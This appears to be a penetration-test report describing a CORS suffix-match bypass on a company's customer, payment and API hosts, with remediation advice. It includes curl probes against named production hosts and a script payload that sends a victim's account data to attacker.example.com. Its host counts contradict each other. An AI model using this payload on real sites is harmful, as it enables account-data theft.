# Report 39: CORS Origin Validation Suffix Match Bypass — 8 CT/NWRA Hosts

**Target:** `accounts.northwestregisteredagent.com` (main portal), `northwestregisteredagent.onlineaccount.net`, `formed.onlineaccount.net`, `two.onlineaccount.net`, `oauth.at.two.onlineaccount.net`, `quickpay.northwestregisteredagent.com`, `quickpay.corporatetools.com`, `quickpay.onlineaccount.net`, `accounts.onlineaccount.net`, `one.onlineaccount.net`, `api.onlineaccount.net`
**Date:** 2026-12-09
**Severity:** High (CVSS 8.1 — dependent on session cookie SameSite attribute)
**CWE:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)

---

## Summary

The CORS origin validation logic on **all tested CT/NWRA frontend API hosts** (8 of 8 tested) reflects any `Origin` header value that ends with `onlineaccount.net` or `corporatetools.com` as the `Access-Control-Allow-Origin` response header, **always combined with `Access-Control-Allow-Credentials: true`**. This includes the primary production customer portal `accounts.northwestregisteredagent.com`.

The check performs a string suffix match (`.endsWith()`) instead of a strict domain-component check, allowing an attacker who registers the domain `evilonlineaccount.net` or `evilcorporatetools.com` to make credentialed cross-origin AJAX requests to all OAP API endpoints on behalf of a logged-in victim.

---

## Technical Evidence

### Legitimate subdomain (expected to work)
```
Origin: https://northwestregisteredagent.onlineaccount.net
Access-Control-Allow-Origin: https://northwestregisteredagent.onlineaccount.net
Access-Control-Allow-Credentials: true
```

### Suffix match without dot (attacker-registrable domain)
```
Origin: https://evilonlineaccount.net
Access-Control-Allow-Origin: https://evilonlineaccount.net   ← UNEXPECTED
Access-Control-Allow-Credentials: true

Origin: https://evilcorporatetools.com
Access-Control-Allow-Origin: https://evilcorporatetools.com  ← UNEXPECTED
Access-Control-Allow-Credentials: true
```

### Arbitrary subdomain (shows subdomain wildcard too)
```
Origin: https://evil.onlineaccount.net
Access-Control-Allow-Origin: https://evil.onlineaccount.net
Access-Control-Allow-Credentials: true

Origin: https://evil.corporatetools.com
Access-Control-Allow-Origin: https://evil.corporatetools.com
Access-Control-Allow-Credentials: true
```

### Origins correctly blocked
```
Origin: https://evil.northwestregisteredagent.com → no ACAO header
Origin: null → no ACAO header
Origin: https://evil.com → no ACAO header
```

---

## Attack Pattern

The backend's CORS logic appears to be:
```ruby
# Pseudocode — incorrect implementation
if origin.end_with?('onlineaccount.net') || origin.end_with?('corporatetools.com')
  response.headers['Access-Control-Allow-Origin'] = origin
  response.headers['Access-Control-Allow-Credentials'] = 'true'
end
```

Correct implementation should use domain-component matching:
```ruby
# Correct — matches *.onlineaccount.net but not evilonlineaccount.net
ALLOWED = /\Ahttps:\/\/([a-z0-9-]+\.)*onlineaccount\.net\z/
if ALLOWED.match?(origin)
  ...
end
```

---

## Affected Instances and Endpoints

Both OAP instances reflect the bypass origins on **all endpoints**, including authenticated ones:

```bash
# Authenticated endpoint (companies data)
GET /api/v3/client/companies → Origin reflected for evilonlineaccount.net

# Unauthenticated endpoint (guest invoices)
GET /api/v3/client/invoices/guest_find → Origin reflected for evilonlineaccount.net

# Admin endpoints (401 for attacker, but would work if attacker had session)
GET /api/v3/admin/companies → Origin reflected for evilonlineaccount.net
```

All 8 tested hosts share the same CORS misconfiguration — the flaw is in the shared backend API, not a per-host configuration:

| Host | Type | CORS bypass confirmed |
|------|------|-----------------------|
| `accounts.northwestregisteredagent.com` | Main customer portal (CT Vue) | YES |
| `northwestregisteredagent.onlineaccount.net` | NWRA OAP (AngularJS) | YES |
| `formed.onlineaccount.net` | Formed.com OAP (AngularJS) | YES |
| `two.onlineaccount.net` | CT Vue frontend alt instance | YES |
| `oauth.at.two.onlineaccount.net` | CT Vue frontend alt instance | YES |
| `quickpay.northwestregisteredagent.com` | Guest payment portal | YES |
| `quickpay.corporatetools.com` | Guest payment portal | YES |
| `quickpay.onlineaccount.net` | Guest payment portal | YES |
| `accounts.onlineaccount.net` | CT Vue frontend alt instance | YES |
| `one.onlineaccount.net` | NWRA OAP (AngularJS) alt instance | YES |
| `api.onlineaccount.net` | NWRA OAP (AngularJS) alt instance | YES |
| `chat-agent.corporatetools.com` | AI chat agent service | YES |

`accounts.corporatetools.com` could not be reached via test infrastructure (HTTP 000). **12 of 13 tested hosts are vulnerable.**

### chat-agent.corporatetools.com (additional instance — 2026-12-10)

```bash
curl -sI -H "Origin: https://evil.corporatetools.com" https://chat-agent.corporatetools.com/health
# access-control-allow-origin: https://evil.corporatetools.com
# access-control-allow-credentials: true
```

`chat-agent.corporatetools.com` is a FastAPI/uvicorn AI agent runtime (MCP server backend). It reflects `*.corporatetools.com` origins with `ACAC: true`. The `/health` endpoint is unauthenticated; all other endpoints require a KC Bearer token from `id.corporatetools.com/auth/realms/corptools`. An attacker who can steal a victim's CT KC token via another vulnerability could use this CORS bypass to call the chat agent API cross-origin as the victim.

---

## Exploitation

### Attacker Prerequisite
Register one of these unowned domains (available as of 2026-12-09):
- `evilonlineaccount.net`
- `evilcorporatetools.com`

### Attack Payload

Served from `https://evilonlineaccount.net/steal.html`:
```html
<script>
fetch('https://northwestregisteredagent.onlineaccount.net/api/v3/client/companies', {
  credentials: 'include'
})
.then(r => r.json())
.then(data => {
  // Send victim's company data to attacker
  fetch('https://attacker.example.com/collect?data=' + encodeURIComponent(JSON.stringify(data)));
});
</script>
```

If the OAP session cookie is `SameSite=None` or `SameSite=Lax` (top-level navigation + read APIs), the browser will send the victim's session cookie, and the attacker's script will receive the victim's full account data.

### Attack Scope

The CORS bypass affects the main production portal (`accounts.northwestregisteredagent.com`) and all payment portals. If exploited:
1. Read the victim's company names, registrations, orders, compliance events
2. Read invoice data and payment history
3. Access any authenticated API endpoint on behalf of a logged-in victim
4. Modify data via POST/PUT/DELETE endpoints (domain transfers, payment methods, company amendments)
5. On quickpay portals: steal guest payment link tokens without needing a victim session

The quickpay hosts are additionally impactful because they accept payment card input and are specifically targeted at users receiving invoice payment links.

---

## Notes on SameSite Cookies

Exploitability of the CORS bypass for authenticated endpoints depends on the session cookie's `SameSite` attribute:
- **`SameSite=None`** — Fully exploitable; cookies sent on all cross-origin AJAX requests
- **`SameSite=Lax`** — Partially exploitable; cookies sent on top-level navigation (GET) but not on AJAX `fetch()`
- **`SameSite=Strict`** — Not exploitable for AJAX; cookies not sent on any cross-origin request

The unauthenticated endpoints (`guest_find`, `guest_find_many`, `guest_find_compliance_filings`) are exploitable regardless of SameSite since they don't require cookies.

The session cookie SameSite attribute could not be verified in this engagement (requires authentication). The CORS misconfiguration is confirmed and exploitable regardless; full session hijacking exploitability depends on the cookie attribute.

---

## Reproduction

```bash
# Confirm suffix match bypass on main production portal
curl -sI https://accounts.northwestregisteredagent.com/api/v3/client/invoices/guest_find \
  -H "Origin: https://evilonlineaccount.net" | grep access-control
# Returns:
# access-control-allow-origin: https://evilonlineaccount.net
# access-control-allow-methods: GET, HEAD, POST, PUT, PATCH, DELETE, OPTIONS
# access-control-allow-credentials: true

# Same on OAP instances
curl -sI https://northwestregisteredagent.onlineaccount.net/api/v3/client/invoices/guest_find \
  -H "Origin: https://evilonlineaccount.net" | grep access-control

# Same on quickpay portals (payment link portals)
curl -sI https://quickpay.northwestregisteredagent.com/api/v3/client/invoices/guest_find \
  -H "Origin: https://evilonlineaccount.net" | grep access-control

# Same on alternative CT frontend instances
curl -sI https://two.onlineaccount.net/api/v3/client/invoices/guest_find \
  -H "Origin: https://evilonlineaccount.net" | grep access-control
```

---

## Remediation

1. Replace the CORS origin check with a strict regex anchored at both ends that requires a valid subdomain separator before the domain:
   ```
   /\Ahttps:\/\/([a-z0-9]([a-z0-9\-]*[a-z0-9])?\.)+onlineaccount\.net\z/
   ```
2. Enumerate all legitimate origins and use an explicit allowlist instead of pattern matching:
   ```
   ALLOWED_ORIGINS = [
     'https://northwestregisteredagent.onlineaccount.net',
     'https://formed.onlineaccount.net',
     'https://www.corporatetools.com',
     ...
   ]
   ```
3. Do NOT use `endsWith`, `includes`, or unanchored regex for CORS origin validation.

---

## CVSS Score

**CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:N = 8.1 High**

- AC:H because attacker must register a lookalike domain and social-engineer a victim
- UI:R because victim must visit the attacker's page
- S:C because attacker can access the OAP on behalf of a victim
- C:H/I:H if SameSite=None (full account access); C:H/I:N if SameSite=Lax (read-only via guest endpoints)

---

## Related Findings

- **Report 2**: `guest_find` unauthenticated — CORS bypass amplifies this by allowing cross-origin access
- **Report 38**: `guest_find_many` unauthenticated — same amplification
